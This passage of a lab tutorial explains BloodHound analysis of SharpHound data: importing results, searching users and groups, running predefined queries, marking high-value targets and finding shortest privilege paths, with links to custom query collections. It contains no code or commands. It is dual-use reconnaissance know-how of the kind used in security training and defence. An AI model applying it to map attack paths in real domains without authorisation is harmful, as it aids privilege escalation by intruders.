<figure><img src="../../.gitbook/assets/image (3231).png" alt=""><figcaption></figcaption></figure>

### SharpHound result <a href="#sharphound-collection-sharphound-result" id="sharphound-collection-sharphound-result"></a>

SharpHound usually generates:

* a `.zip` file containing the data;
* sometimes a log file.

We then transfer the `.zip` file to the Linux machine, then import it into BloodHound by drag and drop.

<figure><img src="../../.gitbook/assets/image (3232).png" alt=""><figcaption></figcaption></figure>

---

## Analysis in BloodHound <a href="#bloodhound-analysis" id="bloodhound-analysis"></a>

### Search for a user <a href="#bloodhound-analysis-search-for-a-user" id="bloodhound-analysis-search-for-a-user"></a>

In BloodHound, you can search for a user, for example:

* user1

<figure><img src="../../.gitbook/assets/image (3233).png" alt=""><figcaption></figcaption></figure>

BloodHound then displays:

* its groups;
* its relationships;
* their rights;
* linked machines;
* known sessions;
* possible attack paths.

<figure><img src="../../.gitbook/assets/image (3234).png" alt=""><figcaption></figcaption></figure>

### View direct members of a group <a href="#bloodhound-analysis-view-direct-members-of-a-group" id="bloodhound-analysis-view-direct-members-of-a-group"></a>

You can select a domain group and display its **Direct Members**.

This allows you to know which users or groups are direct members of a given group.

<figure><img src="../../.gitbook/assets/image (3235).png" alt=""><figcaption></figcaption></figure>

### Use the Analysis tab <a href="#bloodhound-analysis-use-the-analysis-tab" id="bloodhound-analysis-use-the-analysis-tab"></a>

The **Analysis** tab contains very useful predefined queries.

Examples:

* find all Domain Admins;
* find paths to Domain Admins;
* find users with local administrator rights;
* find active sessions;
* find paths to high-value targets.

<figure><img src="../../.gitbook/assets/image (3236).png" alt="" width="467"><figcaption></figcaption></figure>

### Example with a group `Executives` <a href="#bloodhound-analysis-example-with-a-group-executives" id="bloodhound-analysis-example-with-a-group-executives"></a>

In your lab:

1. a `Executives` group is created;
2. this group is associated with the `Administrators` group or a privileged group;
3. user `user4` is added to the `Executives` group.

In BloodHound, we can then see that:

user4 → Executives → Administrators

<figure><img src="../../.gitbook/assets/image (3237).png" alt=""><figcaption></figcaption></figure>

This shows a privilege path.

### Mark a user as High Value <a href="#bloodhound-analysis-mark-a-user-as-high-value" id="bloodhound-analysis-mark-a-user-as-high-value"></a>

In BloodHound, you can mark a user or group as **High Value Target**.

<figure><img src="../../.gitbook/assets/image (3238).png" alt=""><figcaption></figcaption></figure>

Then, we can use:

`Shortest Paths to High Value Targets`

BloodHound then displays the shortest paths to reach this target.

<figure><img src="../../.gitbook/assets/image (3239).png" alt=""><figcaption></figcaption></figure>

### Menu Help <a href="#bloodhound-analysis-menu-help" id="bloodhound-analysis-menu-help"></a>

BloodHound often provides explanations in its help menu or in relationship details.

<figure><img src="../../.gitbook/assets/image (3241).png" alt=""><figcaption></figcaption></figure>

You can find there:

* explanations about the relationship type;
* command examples;
* GitHub references;
* technical references;
* sometimes links to NIST, blogs or videos.

<figure><img src="../../.gitbook/assets/image (3240).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3242).png" alt="" width="563"><figcaption></figcaption></figure>

---

## BloodHound Custom Queries <a href="#custom-queries-bloodhound" id="custom-queries-bloodhound"></a>

### Objective <a href="#custom-queries-bloodhound-objective" id="custom-queries-bloodhound-objective"></a>

**custom queries** allow you to add custom queries in BloodHound.

{% embed url="https://github.com/hausec/Bloodhound-Custom-Queries" %}

{% embed url="https://github.com/CompassSecurity/BloodHoundQueries" %}

They are used to find more quickly:

* specific paths;
* misconfigurations;
* privileged users;
* sensitive groups;
* dangerous relationships;
* poorly configured delegations.
